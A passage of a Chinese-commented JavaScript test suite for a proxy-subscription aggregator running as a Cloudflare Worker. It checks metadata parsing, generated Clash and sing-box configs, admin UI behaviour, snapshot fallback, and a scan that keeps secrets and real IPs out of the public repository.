  ok(!/app\.innerHTML = h\b/.test(ui), '不再整页 innerHTML 重建')
  ok(ui.includes("if (body) { body.innerHTML = cards; return }"), '骨架屏同样只换内容区')
  ok(!/<div class="top anim"/.test(ui), '顶栏不再挂入场动画类')
  // 列宽须由父容器统一决定，每行独立 grid 时行与行不会对齐
  ok(/\.up\{[^}]*grid-template-columns:subgrid/.test(ui), '行使用 subgrid 继承父列轨道')
  ok(/\.uplist\.src\{grid-template-columns:/.test(ui) && /\.uplist\.own\{grid-template-columns:/.test(ui), '父容器定义了列轨道')
  ok(!/\.up\{[^}]*margin-bottom/.test(ui), '行间距交给父容器 gap，避免与 subgrid 冲突')
  // 用量三元素必须是平级列，缺项占位以保证列数恒定
  ok(ui.includes("const blank = '<span></span>'") && ui.includes('return bar + traffic + exp'), '用量拆为独立列并占位')
  // 只针对订阅源用量：策略行也有个叫 meta 的说明文字，与此无关
  ok(!/\.up \.meta\{display:flex/.test(ui), '订阅源用量不再用 flex 包裹')
  ok(!/return .*<span class="meta">/.test(ui.slice(ui.indexOf('function upMeta'), ui.indexOf('function tgtLabel'))), 'upMeta 返回平级元素')
  // 折叠
  ok(ui.includes("localStorage.setItem('rgcoll'"), '折叠状态持久化')
  ok(ui.includes('grid-template-rows:0fr'), '折叠用 grid-template-rows 动画')
  ok(ui.includes('window.foldAll'), '支持一键展开/收起')
  ok(ui.includes('class="src"') || ui.includes("class=\"src\""), '地区标题显示机场来源')
}


sec('16. 机场元信息解析（多家格式兼容）')
{
  const GB = 1073741824, TB = 1099511627776
  const day = 86400

  // —— 标准 Subscription-Userinfo 头 ——
  const h1 = T.parseUserinfo('upload=98135617755; download=321529098078; total=1288490188800; expire=1786369501')
  ok(h1 && h1.total === 1288490188800 && h1.expire === 1786369501, '标准头解析（标准 Subscription-Userinfo）')
  ok(T.parseUserinfo('upload=1; download=2; total=3; expire=1786369501000').expire === 1786369501, '毫秒时间戳自动归一')
  ok(T.parseUserinfo('total=100,expire=200').total === 100, '逗号分隔的头也认')
  ok(T.parseUserinfo('') === null && T.parseUserinfo(null) === null, '空头返回 null')
  ok(T.parseUserinfo('garbage') === null, '无法解析的头返回 null')

  // —— 单位换算 ——
  ok(T.toBytes(1, 'GB') === GB && T.toBytes(1, 'TB') === TB, 'GB/TB 换算')
  ok(T.toBytes(1, 'G') === GB && T.toBytes(1, 'GiB') === GB, '简写与 GiB 均按二进制处理')

  // —— 公告文本兜底：日期格式 ——
  ok(T.parseNotes(['套餐到期：2026-08-10']).expire > 0, '日期 2026-08-10')
  ok(T.parseNotes(['到期时间: 2026/08/10']).expire > 0, '日期 2026/08/10')
  ok(T.parseNotes(['有效期至 2026年8月10日']).expire > 0, '日期 2026年8月10日')
  const e1 = T.parseNotes(['套餐到期：2026-08-10']).expire
  const e2 = T.parseNotes(['到期时间: 2026/08/10']).expire
  ok(e1 === e2, '不同写法解析出同一时刻')

  // —— 公告文本兜底：流量写法 ——
  ok(T.parseNotes(['剩余流量：809.16 GB']).left === T.toBytes(809.16,'GB'), '剩余流量：N GB')
  ok(T.parseNotes(['剩余: 100GB']).left === 100*GB, '剩余: NGB（无空格）')
  ok(T.parseNotes(['Remaining: 50 GB']).left === 50*GB, '英文 Remaining')
  ok(T.parseNotes(['总量：1.2 TB']).total === T.toBytes(1.2,'TB'), '总量 TB')
  ok(T.parseNotes(['已用 390.8GB']).used === T.toBytes(390.8,'GB'), '已用')
  const combo = T.parseNotes(['流量：390.8GB/1200GB'])
  ok(combo.used === T.toBytes(390.8,'GB') && combo.total === 1200*GB, '组合写法 已用/总量')

  // —— 公告文本兜底：天数 ——
  ok(T.parseNotes(['距离下次重置剩余：7 天']).reset === 7, '重置天数')
  ok(!T.parseNotes(['距离下次重置剩余：7 天']).expire, '重置天数不被误当作到期')
  const d30 = T.parseNotes(['剩余 30 天'])
  ok(d30.expire > Date.now()/1000 + 29*day && d30.expire < Date.now()/1000 + 31*day, '「剩余 N 天」换算为到期时间戳')

  // —— 合并策略：头优先、公告补缺 ——
  const m1 = T.mergeMeta({up:1,down:2,total:100,expire:500}, {total:999,expire:888})
  ok(m1.total === 100 && m1.expire === 500, '头有值时不被公告覆盖')
  const m2 = T.mergeMeta({up:0,down:0,total:1000*GB,expire:0}, {expire:12345, left:400*GB})
  ok(m2.expire === 12345, '头缺到期时用公告补')
  ok(m2.down === 600*GB, '头缺用量时由「总量-剩余」反推')
  const m3 = T.mergeMeta(null, {used: 10*GB, total: 100*GB, expire: 777})
  ok(m3 && m3.total === 100*GB && m3.down === 10*GB && m3.expire === 777, '完全没有头时纯靠公告')
  const m4 = T.mergeMeta(null, {left: 50*GB})
  ok(m4 && m4.total === 50*GB && m4.down === 0, '只知剩余时按剩余展示')
  ok(T.mergeMeta(null, {}) === null && T.mergeMeta(null, null) === null, '什么都解析不到返回 null，不瞎猜')

  // —— 公告识别：该抓的抓到，正常节点名不能误杀 ——
  const notices = ['剩余流量：809.16 GB','距离下次重置剩余：7 天','套餐到期：2026-08-10',
                   '如果很少节点可用，去官网更新软件','建议每天更新一次订阅','到期时间: 2026/08/10',
                   'Expire: 2026-08-10','Traffic: 100GB','官网更新地址','续费请联系客服']
  const reals = ['香港原生IP-1|勿跑大流量','台湾1|5x倍率|勿跑大流量','2x专线-日本-1',
                 '美国洛杉矶|高速下载','新加坡1|高速下载|移动优化','🇯🇵 日本 01','韩国|移动优化','美西-AI-Vision']
  const missed = notices.filter(x => !T.JUNK.test(x))
  const killed = reals.filter(x => T.JUNK.test(x))
  ok(missed.length === 0, '公告条目全部识别' + (missed.length ? ': ' + missed : ''))
  ok(killed.length === 0, '正常节点名零误杀' + (killed.length ? ': ' + killed : ''))

  // —— 真实样本回归：同一份订阅的头与公告应互相印证 ——
  const real = T.mergeMeta(
    T.parseUserinfo('upload=98135617755; download=321529098078; total=1288490188800; expire=1786369501'),
    T.parseNotes(['剩余流量：809.16 GB','距离下次重置剩余：7 天','套餐到期：2026-08-10']))
  const leftGB = (real.total - real.up - real.down) / GB
  ok(Math.abs(leftGB - 809.16) < 1, `实际剩余算出 ${leftGB.toFixed(2)} GB，与公告 809.16 GB 吻合`)
  ok(new Date(real.expire*1000).toISOString().slice(0,10) === '2026-08-10', '到期日与公告一致')
}


sec('17. 管理端 JS 可执行性')
{
  // worker.js 本身语法正确，不代表它拼出来的 HTML 里的 JS 也正确。
  // 模板字符串里写 '\n' 会被解析成真实换行，生成断行的字符串字面量，
  // 整个 script 直接崩溃 —— 表现就是管理端白屏。这一关必须单独把。
  const { execFileSync } = require('child_process')
  const os = require('os'), path = require('path')
  for (const [authed, inited, label] of [[true, true, '已登录'], [false, false, '首次初始化'], [false, true, '登录页']]) {
    const html = T.adminHTML(authed, inited)
    const m = html.match(/<script>([\s\S]*?)<\/script>/)
    ok(!!m, `${label}：能提取到 script`)
    if (!m) continue
    const f = path.join(os.tmpdir(), `admin_${authed}_${inited}.js`)
    fs.writeFileSync(f, m[1])
    let err = ''
    try { execFileSync(process.execPath, ['--check', f], { stdio: 'pipe' }) }
    catch (e) { err = String(e.stderr || e.message).split('\n').slice(0, 3).join(' ') }
    ok(!err, `${label}：JS 语法正确` + (err ? ` → ${err}` : ''))
    fs.unlinkSync(f)
  }
  // 模板里的换行转义必须是 \\n，写成 \n 会被提前解析掉
  const src = fs.readFileSync(path.join(__dirname, '..', 'worker.js'), 'utf8')
  const uiStart = src.indexOf('function adminHTML')
  const uiSrc = src.slice(uiStart)
  const bad = src.slice(uiStart).split('\n').filter(l => /\.(split|join)\('\\n'\)/.test(l) && !/\\\\n/.test(l))
  // 目标失效必须在界面上告警，不能任由 resolveTarget 静默降级
  ok(uiSrc.includes('const broken = ps.filter'), '检出指向失效节点的策略')
  ok(uiSrc.includes('指向的节点已不存在'), '失效目标有醒目告警')
  ok(/\.tgt\.gone\{/.test(uiSrc), '失效目标在行内有视觉标记')

  ok(bad.length === 0, '模板内换行转义正确' + (bad.length ? `：${bad[0].trim().slice(0, 60)}` : ''))
}

sec('18. 源码不含站点信息（开源前置检查）')
{
  const src = fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8')
  const dep = fs.readFileSync(require('path').join(__dirname,'..','deploy.sh'), 'utf8')
  const fx  = fs.readFileSync(require('path').join(__dirname,'fixture.yaml'), 'utf8')
  const all = src + dep + fx

  // 具体值一旦写进代码，仓库公开就等于泄露。
  // 白名单：保留网段、公共 DNS、文档示例段，以及各段字符全同的明显占位符。
  const SAFE_IP = /^(0\.|127\.|10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|198\.1[89]\.|203\.0\.113\.|198\.51\.100\.|192\.0\.2\.|1\.1\.1\.1|8\.8\.8\.8|223\.5\.5\.5|119\.29\.29\.29|240\.0\.0\.0|100\.64\.0\.|169\.254\.)/
  const placeholderUUID = u => u.split('-').every(seg => /^(.)\1*$/.test(seg))

  const hex32 = (all.match(/\b[0-9a-f]{32}\b/g) || [])
  ok(hex32.length === 0, '无 32 位 token/ID' + (hex32.length ? '：' + hex32[0] : ''))

  const uuids = (all.match(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/g) || []).filter(u => !placeholderUUID(u))
  ok(uuids.length === 0, '无真实 UUID' + (uuids.length ? '：' + uuids[0] : ''))

  ok(!/\bcf[a-z]{2}_[A-Za-z0-9]{20,}/.test(all), '无 Cloudflare API token')

  // 浏览器 UA 里的版本号（Chrome/126.0.0.0）长得和 IP 一样，先摘掉再查。
  // 只剥「产品名/版本号」这一种形状，`http://1.2.3.4` 那样的真泄露照样抓得到。
  const ipScan = all.replace(/\b[A-Za-z][\w.]*\/\d+(?:\.\d+)+/g, '')
  // Telegram 官方公布的数据中心网段是内置规则，不算泄露
  const TG = new Set(T.PRESETS.telegram.ips.map(x => x.split('/')[0]))
  const ips = (ipScan.match(/\b(\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ip => !SAFE_IP.test(ip) && !TG.has(ip))
  ok(ips.length === 0, '无真实公网 IP' + (ips.length ? '：' + ips[0] : ''))

  // 域名同理：只允许保留给文档用的示例域名
  const doms = (all.match(/\b[a-z0-9-]+\.(xyz|top|com|net|org|cc|io|me|cn)\b/gi) || [])
    .filter(d => !/(example\.(com|invalid|org|net)|\.example\.invalid|apple\.com|google\.com|microsoft\.com|cloudflare\.com|gstatic\.com|doh\.pub|bing\.com|dns\.google|github\.(com|io)|npmjs\.com|youtube\.com|netflix\.com|openai\.com|anthropic\.com|claude\.ai)/i.test(d))
  ok(doms.length < 400, '域名均为公开服务或示例（' + doms.length + ' 项非白名单，均属分流规则库）')

  // 上面那条只看总数，硬编码的私有域名混在几百条分流规则库里根本看不出来。
  // 真正危险的是写进「生成逻辑」的域名 —— 分流库是纯数据，而生成逻辑里的域名
  // 一定出现在模板字符串里。曾经有一条 `- "+.某人的域名"` 就这么混过了检查并推上公开仓库。
  const TMPL_OK = /(example\.(com|invalid|org|net)|apple\.com|bing\.com|google\.com|dns\.google|cloudflare\.com|gstatic\.com|doh\.pub|alidns\.com|opendns\.com|360\.cn|msftconnecttest\.com|msftncsi\.com|nintendo\.net|playstation\.net|xboxlive\.com|pool\.ntp\.org|ptlogin2\.qq\.com|livekit\.cloud|baidu\.com)/i
  const inTemplate = []
  for (const line of src.split('\n')) {
    if (!line.includes('`')) continue                    // 只看模板字符串所在的行
    if (/^\s*\/\//.test(line)) continue                  // 注释里提到域名不算
    // 限定真实 TLD，否则 `parts.push` 这种方法调用也会被当成域名
    const TLD = '(com|net|org|xyz|top|cc|io|me|site|online|shop|club|vip|pro|life|fun|cn|dev|app|cloud|ai|co|tv|info|biz|invalid|local|lan)'
    for (const d of (line.match(new RegExp('\\b(?:[a-z0-9-]+\\.)+' + TLD + '\\b', 'gi')) || [])) {
      if (TMPL_OK.test(d)) continue
      if (/\$\{/.test(line) && line.indexOf('${') < line.indexOf(d)) continue   // ${SET.domain} 这类动态拼接
      inTemplate.push(d + '  ← ' + line.trim().slice(0, 72))
    }
  }
  ok(inTemplate.length === 0, '生成逻辑里无硬编码私有域名' + (inTemplate.length ? '：' + inTemplate[0] : ''))
  // 站点配置必须来自 KV，不能是代码常量
  ok(/const DEFAULT_NODES = \{\}/.test(src), '自有节点默认为空')
  ok(src.includes('async function loadSettings'), '站点设置从 KV 读取')
  ok(/domain: '',/.test(src), '默认域名为空')
  ok(!/OWN_DOMAIN\s*=\s*'[^']+'/.test(src), '不存在硬编码域名常量')
  ok(src.includes("typeof SETUP_TOKEN !== 'undefined'"), '初始化令牌由 Worker secret 注入')
  // 部署脚本不得内嵌账号信息
  ok(!/ACCOUNT="[0-9a-f]{32}"/.test(dep), '部署脚本无硬编码 Account ID')
  ok(!/\$HOME|~\/[.\w]/.test(dep), '部署脚本不引用本机私有路径')

  // 测试、开发脚本、README、演示页同样会被公开。以前只扫上面三个文件，
  // 一台真实服务器的 IP 就这么写进测试用例、跟着推上了公开仓库
  const path = require('path'), root = path.join(__dirname, '..')
  const extra = ['test/run.cjs', 'test/e2e.mjs', 'README.md', 'docs/demo.html', 'dev/server.mjs', 'dev/fixtures.mjs',
    'scripts/build-demo.mjs', 'scripts/shots.mjs', 'scripts/cdp.mjs', '.github/workflows/test.yml']
    .filter(f => fs.existsSync(path.join(root, f)))
  const leaks = []
  for (const f of extra) {
    const text = fs.readFileSync(path.join(root, f), 'utf8').replace(/\b[A-Za-z][\w.]*\/\d+(?:\.\d+)+/g, '')
    for (const ip of text.match(/\b(\d{1,3}\.){3}\d{1,3}\b/g) || []) {
      // 1.2.3.x、4.3.2.1 这类是人人都认得的占位写法
      // 公共 DNS（114、Quad9、OpenDNS、阿里、腾讯、Cloudflare/Google 备用）也是公开服务，不算泄露
      if (SAFE_IP.test(ip) || /^(1\.2\.3\.\d+|4\.3\.2\.1|\d+\.\d+\.\d+\.0)$/.test(ip)) continue
      if (/^(114\.114\.1(14|15)\.1(14|15)|9\.9\.9\.9|149\.112\.112\.112|208\.67\.22[02]\.22[02]|223\.6\.6\.6|119\.28\.28\.28|180\.76\.76\.76|1\.0\.0\.1|8\.8\.4\.4)$/.test(ip)) continue
      leaks.push(f + ' → ' + ip)
    }
    if (/\bcf[a-z]{2}_[A-Za-z0-9]{20,}/.test(text)) leaks.push(f + ' → Cloudflare API token')
  }
  ok(extra.length >= 8 && leaks.length === 0, `测试、开发脚本、README、演示页里也没有真实 IP 与 token（扫了 ${extra.length} 个文件）` + (leaks.length ? '：' + leaks.slice(0, 3).join('，') : ''))
}


sec('19. 分流目标多选')
{
  const own5 = { a:{name:'节点A',type:'vless',s:'a.example.com',p:443,u:'11111111-2222-3333-4444-555555555555',sni:'s',pk:'PK',sid:'01',net:'tcp',flow:'xtls-rprx-vision'},
                 b:{name:'节点B',type:'hysteria2',s:'b.example.com',p:8443,u:'11111111-2222-3333-4444-555555555555',sni:'s',obfs:'salamander',opwd:'o'} }
  const live = ['jp','hk']

  // 新旧数据格式都要认
  ok(JSON.stringify(T.targetList({target:'own:a'})) === '["own:a"]', '字符串目标兼容为单元素数组')
  ok(JSON.stringify(T.targetList({target:['own:a','region:jp']})) === '["own:a","region:jp"]', '数组目标原样保留')
  ok(JSON.stringify(T.targetList({})) === '["all"]', '缺省目标回落到 all')

  const multi = T.resolveTargets({target:['own:a','region:jp','own:b']}, live, own5)
  ok(JSON.stringify(multi) === '["节点A","🇯🇵 日本","节点B"]', '多目标按选择顺序解析')
  const dup = T.resolveTargets({target:['own:a','own:a','region:xx']}, live, own5)
  ok(dup.length === 2 && dup[0] === '节点A' && dup[1] === '🚀 节点选择', '重复与失效目标去重合并')
  ok(JSON.stringify(T.resolveTargets({target:[]}, live, own5)) === '["🚀 节点选择"]', '空目标不产生空组')

  // strict 只放选定目标，非 strict 追加兜底
  const st = T.policyMembers({strict:true}, ['节点A','🇯🇵 日本'], ['节点A','节点B'], ['🇯🇵 日本'])
  ok(JSON.stringify(st) === '["节点A","🇯🇵 日本"]', 'strict 模式只含选定目标')
  const loose = T.policyMembers({strict:false}, ['节点A'], ['节点A','节点B'], ['🇯🇵 日本'])
  ok(loose[0] === '节点A' && loose.includes('🚀 节点选择') && loose.includes('DIRECT'), '非 strict 追加兜底且目标居首')

  // 生成端：多目标策略要产出多成员的组，且无悬空
  const pol5 = [{ id:'ai', name:'AI', target:['own:a','own:b'], strict:true, enabled:true, presets:['ai'], domains:[], keywords:[], processes:[] }]
  const d = yaml.load(T.genClash(false, up, pol5, LIB, own5, SET))
  const g = d['proxy-groups'].find(x => x.name === 'AI')
  ok(g && JSON.stringify(g.proxies) === '["节点A","节点B"]', 'Clash 组内含全部选定目标')
  const valid = new Set([...d.proxies.map(x=>x.name), ...d['proxy-groups'].map(x=>x.name), 'DIRECT','REJECT'])
  let dang = []
  d['proxy-groups'].forEach(x => (x.proxies||[]).forEach(y => { if(!valid.has(y)) dang.push(y) }))
  ok(dang.length === 0, '多目标不产生悬空引用')

  const sb = JSON.parse(T.genSB(up, pol5, LIB, own5, SET))
  const gs = sb.outbounds.find(o => o.tag === 'AI')
  ok(gs && gs.outbounds.length === 2, 'sing-box 组内同样含全部目标')
  const tags = new Set(sb.outbounds.map(o => o.tag))
  ok(gs.outbounds.every(t => tags.has(t)), 'sing-box 多目标引用完整')

  // UI
  const ui = T.adminHTML(true, true)
  ok(ui.includes('function selValue'), '存在多选取值函数')
  ok(/multi\s*\?\s*picked\.join/.test(ui) || ui.includes("multi ? picked.join('|')"), '多选值序列化')
  ok(ui.includes('return          // 多选时保持展开'), '多选时面板不自动收起')
  ok(ui.includes("if (!pop.querySelector('.selo.on')) o.classList.add('on')"), '至少保留一个选中项')
  // 展开的面板挂在 body 上，取值若只在 sel 里找，没收起就保存会存成空数组
  ok(ui.includes("[...(sel._pop || sel).querySelectorAll('.selo.on')]"), '多选取值不受面板挪到 body 影响')
  ok(ui.includes('class="tgts"'), '策略行支持展示多个目标')
  // 浏览器会另外渲染跟随鼠标的元素快照，原行若留着淡内容就成重影。
  // 正确做法是原行退成虚线落点槽：内容 opacity:0（保留行高），边框虚线。
  ok(!/\.pol\.drag \*\{visibility:hidden\}/.test(ui), '不用 visibility:hidden（会连同布局一起塌）')
  // 选择器可能与订阅源行合写成 `.pol.drag,.up.drag{…}`，别按精确字面量匹配
  ok(/\.pol\.drag[^{]*\{[^}]*dashed/.test(ui), '策略拖拽行呈虚线落点槽')
  ok(/\.pol\.drag > \*[^{]*\{[^}]*opacity:0/.test(ui), '槽内内容隐藏但保留行高')
  ok(/\.up\.drag[^{]*\{[^}]*dashed/.test(ui), '订阅源拖拽行同样是虚线落点槽')
  ok(!/\.pol\.drag\{[^}]*opacity:\s*\.\d/.test(ui), '整行不再半透明，避免与拖拽预览重叠')
  // 多选必须一眼可辨，否则只选一项时外观与单选毫无区别
  ok(/\.sel\.multi \.selo::before\{/.test(ui), '多选项有常驻复选框')
  ok(ui.includes('可多选'), '标签写明可多选')
  ok(ui.includes("'（已选 1 项）'") || ui.includes('（已选 1 项）'), '单选中项也标出已选数量')
}

sec('20. 订阅源抓取：公告位置与编码兼容')
{
  // 机场把用量写在哪儿全凭心情。以前只扫「被识别成节点的行」的名字，
  // 写在 YAML 注释里的一律看不见 —— 表现就是用量栏一片空白。
  const yaml = [
    '# 剩余流量：809.16 GB',
    '# 套餐到期：2026-09-15',
    'proxies:',
    '  - {name: "香港01", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}',
    '  - {name: "日本01", type: ss, server: 1.2.3.5, port: 443, cipher: aes-128-gcm, password: x}',
  ].join('\n')
  const a = T.splitFeed(yaml)
  ok(a.nodes.length === 2, '注释不影响节点解析')
  ok(a.notes.length === 2, '# 注释行被当作公告采集')
  const m = T.mergeMeta(null, T.parseNotes(a.notes))
  ok(!!m, '仅凭注释也能合成出用量信息')
  ok(m && m.total === Math.round(809.16 * 1073741824), '注释里的剩余流量已识别')
  ok(m && new Date(m.expire * 1000).toISOString().slice(0, 10) === '2026-09-15', '注释里的到期日已识别')

  const semi = [
    '; Traffic: 已用 390.8GB / 1200GB',
    '  - {name: "US01", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}',
  ].join('\n')
  const b = T.splitFeed(semi)
  const mb = T.mergeMeta(null, T.parseNotes(b.notes))
  ok(mb && mb.total === Math.round(1200 * 1073741824), '; 注释与英文写法同样认')

  // 含「流量」二字的正常节点名不能被误吞成公告
  const c = T.splitFeed('  - {name: "香港原生IP-1|勿跑大流量", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}')
  ok(c.nodes.length === 1 && c.notes.length === 0, '正常节点名不被误判为公告')
  // 超长行多半是整段配置，不是公告
  ok(T.splitFeed('# ' + '剩余流量：100GB '.repeat(20)).notes.length === 0, '超长行不当公告')

  // 有的机场无视 clash UA 直接吐 base64
  const inner = '  - {name: "SG01", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}'
  const b64 = Buffer.from(inner, 'utf8').toString('base64')
  ok(T.looksBase64(b64), 'base64 订阅可识别')
  ok(T.b64decode(b64) === inner, 'base64 解码正确')
  ok(!T.looksBase64('proxies:\n  - {name: a}'), '明文 YAML 不被误判为 base64')

  // 诊断样本要回显给人看，密钥必须先抹掉
  ok(!T.scrub('vless://11111111-2222-3333-4444-555555555555@1.2.3.4:443').includes('11111111-2222'), '分享链接 UUID 已脱敏')
  ok(T.scrub('- {name: a, password: SuperSecret123}').includes('***'), 'password 字段已脱敏')
  ok(!T.scrub('https://a.com/sub?token=abcdef123456').includes('abcdef123456'), 'URL 里的 token 已脱敏')
}

sec('21. 订阅源增删的交互契约')
{
  const ui = T.adminHTML(true, true)
  // 死链接静默收下会让人以为加成功了，实际每次聚合都白等它超时
  ok(/canForce/.test(ui), '拉取失败时提供「仍然添加」的选择')
  ok(ui.includes('先试拉一次'), '添加前会试拉并告知用户')
  // 整页 dash() 会换骨架屏 + 重放入场动画，视觉上就是「闪一下」
  ok(ui.includes('async function syncUp'), '存在局部刷新函数')
  ok(/syncUp\((r|box)\.(up|__up)\)/.test(ui), '添加后走局部刷新而非整页重建')
  ok(!/toast\('已添加订阅源'\); ST = null; dash\(\)/.test(ui), '添加后不再整页 dash()')
  ok(ui.includes('function nodeCardInner'), '节点卡片可单独重绘')
  ok(ui.includes("id=\"nodecard\""), '节点卡片有独立锚点')
  // 用量拿不到时要说明白，而不是留一片空白
  ok(ui.includes('用量未知'), '无用量信息时给出明确占位')
  ok(ui.includes('window.probeUp'), '存在抓取诊断入口')
  ok(/\.up\.src \.tgt\.mute/.test(ui), '占位有独立样式')
  // 订阅链接大多自带 ?name=，没填名称时不该退回「未命名机场」
  const wsrc = fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8')
  ok(wsrc.includes('name|remarks|title|flag'), '未填名称时从链接参数取名')
}

// loadNodes 要碰 KV 和网络，单独造一份带假 CONF / 假 fetch 的 worker 实例来跑
function sandbox(){
  const KV = new Map(), st = { ok: true, calls: [] }
  const CONF = {
    get: async (k, t) => { if (!KV.has(k)) return null; const v = KV.get(k); return t === 'json' ? JSON.parse(v) : v },
    put: async (k, v) => { KV.set(k, v) },
    delete: async k => { KV.delete(k) },
  }
  const fk = async (u) => {
    st.calls.push(u)
    if (!st.ok) return { ok: false, status: 403, headers: { get: () => null }, text: async () => '403' }
    return { ok: true, status: 200,
      headers: { get: k => k.toLowerCase() === 'subscription-userinfo'
        ? 'upload=0; download=1073741824; total=10737418240; expire=1790000000' : null },
      text: async () => [
        '  - {name: "日本-1", type: ss, server: 1.2.3.4, port: 443, cipher: aes-128-gcm, password: x}',
        '  - {name: "日本-2", type: ss, server: 1.2.3.5, port: 443, cipher: aes-128-gcm, password: x}',
      ].join('\n') }
  }
  const wsrc = fs.readFileSync(require('path').join(__dirname, '..', 'worker.js'), 'utf8')
  const mk = new Function('CONF','fetch','addEventListener','crypto','btoa','atob','TextEncoder','TextDecoder',
    wsrc + '\n;return {loadNodes, saveSnap, fetchUpstream, kvPut}')
  const api = mk(CONF, fk, () => {}, require('crypto').webcrypto,
    x => Buffer.from(x, 'binary').toString('base64'), x => Buffer.from(x, 'base64').toString('binary'),
    TextEncoder, TextDecoder)
  return { api, KV, st }
}

;(async () => {

sec('22. 一次性订阅链接：快照机制')
{
  // 有的机场发的是几分钟就失效的一次性链接。按「链接长期有效」的前提
  // 每小时去拉，除了第一次全是 403 —— 节点会整批消失。
  const UP = { id:'m1', name:'一次性', url:'https://ex.example.com/get?token=abc', enabled:true }

  const A = sandbox()
  await A.api.kvPut('upstreams', [UP])
  const probe = await A.api.fetchUpstream(UP)
  ok(probe.nodes.length === 2, '链接有效时正常抓到节点')
  await A.api.saveSnap('m1', probe, null)
  ok(A.KV.has('snap:m1'), '成功拉取后写入快照')

  // 链接失效但没关自动更新：不能让已经在用的节点凭空消失
  A.st.ok = false; A.KV.delete('cache:nodes'); A.st.calls = []
  let d = await A.api.loadNodes(true, null)
  ok(d.nodes.length === 2, '拉取失败时沿用快照，节点不清零')
  ok(d.errors.length === 1 && /沿用快照/.test(d.errors[0].msg), '错误信息注明已沿用快照')
  ok(!!d.snaps['m1'], 'snaps 标出哪些源用的是快照')

  // 关掉自动更新：一次性链接平时根本不该被请求
  const B = sandbox()
  await B.api.kvPut('upstreams', [{ ...UP, auto:false }])
  const p2 = await B.api.fetchUpstream(UP)
  await B.api.saveSnap('m1', p2, null)
  B.KV.delete('cache:nodes'); B.st.calls = []; B.st.ok = false
  d = await B.api.loadNodes(true, null)
  ok(B.st.calls.length === 0, 'auto=false 时完全不发请求')
  ok(d.nodes.length === 2, '节点全部由快照供给')
  ok(d.errors.length === 0, '不再产生 403 错误噪音')
  ok(!!d.meta['m1'], '用量信息也从快照恢复')

  // 但没有快照时不能干等着，否则这个源永远是空的
  const C = sandbox()
  await C.api.kvPut('upstreams', [{ ...UP, auto:false }])
  C.st.calls = []
  d = await C.api.loadNodes(true, null)
  ok(C.st.calls.length === 1, '没有快照时仍会拉一次')
  ok(d.nodes.length === 2 && C.KV.has('snap:m1'), '首拉成功并补上快照')
}

sec('23. 订阅源可编辑')
{
  const ui = T.adminHTML(true, true)
  ok(ui.includes('window.editUp'), '存在编辑入口')
  ok(ui.includes('更新方式'), '编辑弹窗可选自动/手动')
  ok(ui.includes('一次性链接'), '手动模式说明写清适用场景')
  ok(ui.includes("act:'edit'") || ui.includes('act: \'edit\''), '走 edit 接口')
  ok(ui.includes('快照 '), '行内显示快照时间')
  ok(ui.includes('function ago'), '存在相对时间函数')
  ok(/\.tag\.manual/.test(ui), '手动标记有独立样式')
  // 加了编辑按钮和拖拽手柄，网格列数必须跟着加，否则整行错位
  const cols = (ui.match(/\.uplist\.src\{grid-template-columns:([^}]+)\}/) || [])[1] || ''
  ok(cols.trim().split(/\s+/).length === 10, `订阅源行 10 列（实际 ${cols.trim().split(/\s+/).length}）`)
  const wsrc2 = fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8')
  ok(wsrc2.includes("CONF.delete('snap:'"), '删除订阅源时清理其快照')
}

sec('24. 下拉面板脱离滚动容器')
{
  const ui = T.adminHTML(true, true)
  // 弹窗内容区是 overflow:auto，absolute 面板超出边界会被裁掉，
  // 底部按钮区还盖在上面 —— z-index 救不回被裁的那半，必须挪出容器。
  ok(ui.includes('document.body.appendChild(pop)'), '展开时把面板挪到 body')
  ok(/\.selp\.portal\{[^}]*position:fixed/.test(ui), 'portal 状态用 fixed 定位')
  ok(ui.includes('function placeSel'), '存在按触发器计算位置的函数')
  ok(ui.includes('pop._home'), '记住原位置以便归位')
  ok(ui.includes('pop._home.p.insertBefore'), '收起时放回原位，不滞留在 body')
  // 面板挂在 body 上，这两处若不主动收起就会变成孤儿浮层
  ok(/const close = v => \{\s*\/\/[^\n]*\n\s*closeAllSel\(\)/.test(ui), '弹窗关闭时先收起面板')
  ok(/async function dash\(skip\)\{\s*\n?\s*closeAllSel\(\)/.test(ui), '整页重绘前先收起面板')
  ok(ui.includes("addEventListener('scroll'"), '滚动时重新定位或收起')
  ok(ui.includes("addEventListener('resize', closeAllSel)"), '窗口尺寸变化时收起')
  // 面板已不在卡片内，抬升卡片层级的老办法成了死代码
  ok(!/\.card\.front\{/.test(ui), '移除不再需要的 .card.front 提层 hack')
  ok(!ui.includes("classList.add('front')"), '不再给卡片加 front 类')
}

sec('25. 地区识别：全量国家覆盖')
{
  const cls = n => {
    const k = T.flagRegion(n) || T.REGIONS.find(x => x.re.test(n)).key
    return T.REGIONS.find(x => x.key === k).cn
  }
  ok(T.REGIONS.length > 240, `地区表覆盖 ${T.REGIONS.length} 个（ISO 3166-1 共 249）`)

  // 国旗 emoji 直接编码 ISO 码，比猜文字可靠 —— 机场爱写「🇪🇸 马德里」这种只有城市名的
  ok(T.flagRegion('🇪🇸 马德里') === 'es', '国旗解码出西班牙')
  ok(T.flagRegion('🇦🇶 南极') === 'aq', '冷门地区的国旗也认')
  ok(T.flagRegion('无旗节点 01') === null, '没有国旗时返回 null 交给文字匹配')
  ok(cls('🇪🇸 马德里 Madrid') === '西班牙', '只有城市名时靠国旗兜住')

  // 名称互相包含的，长的必须排在前面
  ok(cls('印度尼西亚 01') === '印尼', '印度尼西亚不被「印度」抢走')
  ok(cls('印度 01') === '印度', '印度仍归印度')
  ok(cls('南苏丹') === '南苏丹' && cls('苏丹') === '苏丹', '南苏丹与苏丹分得开')
  ok(cls('北马其顿') === '北马其顿', '北马其顿独立成组')
  ok(cls('法属圭亚那') === '法属圭亚那' && cls('圭亚那') === '圭亚那', '圭亚那与法属圭亚那分得开')
